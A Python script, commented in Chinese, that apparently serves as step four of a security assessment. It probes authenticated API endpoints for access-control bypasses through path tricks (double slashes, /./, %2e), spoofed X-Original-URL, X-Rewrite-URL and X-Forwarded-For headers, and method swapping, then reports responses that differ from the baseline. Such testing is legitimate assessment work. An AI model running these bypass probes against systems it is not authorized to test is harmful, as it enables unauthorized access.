#!/usr/bin/env python3
"""Q22 第四步：对有鉴权的接口做路径/头/方法变体绕过测试（只读）。

用法：
  python3 variants_probe.py -b https://TARGET --proxy http://127.0.0.1:7897 \
      -f targets.tsv -o variants.csv --rate 2.0
targets.tsv 每行：METHOD<TAB>PATH<TAB>BODY(可空, POST 用 {})
"""
import argparse
import csv
import json
import sys
import time
from unauth_probe import send, classify


def make_variants(method, path, body):
    p = path.rstrip("/")
    out = []

    def add(label, m, pp, b, headers, note=""):
        out.append({"label": label, "method": m, "path": pp, "body": b, "headers": headers, "note": note})

    add("基线(无凭据)", method, path, body, {})
    add("末尾加斜杠", method, p + "/", body, {}, "如 /api/admin/")
    add("双斜杠", method, "/" + path.lstrip("/").replace("/", "//", 1), body, {}, "如 //api/admin")
    add("路径归一化 /./", method, p + "/./" if not p.endswith("/.") else path, body, {})
    add("编码的点 /%2e/", method, p + "/%2e/", body, {}, "如 /api/admin/%2e/")
    add("X-Original-URL", method, path, body, {"X-Original-URL": path})
    add("X-Rewrite-URL", method, path, body, {"X-Rewrite-URL": path})
    add("X-Forwarded-For: 127.0.0.1", method, path, body, {"X-Forwarded-For": "127.0.0.1", "X-Real-IP": "127.0.0.1"})
    swapped = "POST" if method == "GET" else "GET"
    add("方法互换 %s→%s" % (method, swapped), swapped, path, "{}" if swapped == "POST" else None, {})
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("-b", "--base", required=True)
    ap.add_argument("--proxy", default="")
    ap.add_argument("-f", "--file", required=True)
    ap.add_argument("-o", "--out", required=True)
    ap.add_argument("--rate", type=float, default=2.0)
    ap.add_argument("--label", default="")
    args = ap.parse_args()

    targets = []
    for line in open(args.file, encoding="utf-8"):
        line = line.rstrip("\n")
        if not line or line.startswith("#"):
            continue
        parts = (line.split("\t") + ["", ""])[:3]
        targets.append((parts[0].strip().upper(), parts[1].strip(), parts[2] or None))

    interval = 1.0 / args.rate
    last = [0.0]

    rows, details = [], []
    for method, path, body in targets:
        base_res = None
        for v in make_variants(method, path, body):
            wait = last[0] + interval - time.time()
            if wait > 0:
                time.sleep(wait)
            last[0] = time.time()
            r = send(args.base, args.proxy, v["method"], v["path"], v["body"], v["headers"])
            if base_res is None:
                base_res = r
                verdict, reason = classify(path, r, r)
            else:
                changed = r["status"] != base_res["status"] or abs(r["len"] - base_res["len"]) > max(30, 0.05 * max(base_res["len"], 1))
                verdict, reason = classify(path, r, r)
                if changed and verdict not in ("有鉴权", "路由不存在", "前端回退页(误报)"):
                    verdict = "变体差异"
                    reason = "变体响应与基线不同: 基线 %d/%d vs 变体 %d/%d" % (base_res["status"], base_res["len"], r["status"], r["len"])
                elif changed:
                    verdict = "变体差异"
                    reason = "状态/长度变化: 基线 %d/%d vs 变体 %d/%d" % (base_res["status"], base_res["len"], r["status"], r["len"])
                else:
                    verdict = "无差异"
                    reason = "与基线一致 %d/%d" % (r["status"], r["len"])
            rows.append([method, path, v["label"], v["method"], v["path"], verdict, r["status"], r["len"], reason])
            details.append({"target": "%s %s" % (method, path), "variant": v["label"], "req_method": v["method"],
                            "req_path": v["path"], "headers": v["headers"], "status": r["status"], "len": r["len"],
                            "verdict": verdict, "reason": reason,
                            "snippet": r["body"][:300].decode("utf-8", "replace")})
            if verdict == "变体差异":
                print("[!] %s %s | %s -> %d/%d %s" % (method, path, v["label"], r["status"], r["len"], reason), file=sys.stderr)

    with open(args.out, "w", newline="", encoding="utf-8-sig") as f:
        w = csv.writer(f)
        w.writerow(["target_method", "target_path", "variant", "req_method", "req_path", "verdict", "status", "len", "reason"])
        w.writerows(rows)
    json.dump(details, open(args.out.rsplit(".", 1)[0] + ".json", "w", encoding="utf-8"), ensure_ascii=False, indent=1)
    print("[*] %s: %d targets, %d requests -> %s" % (args.label or args.base, len(targets), len(rows), args.out), file=sys.stderr)


if __name__ == "__main__":
    main()
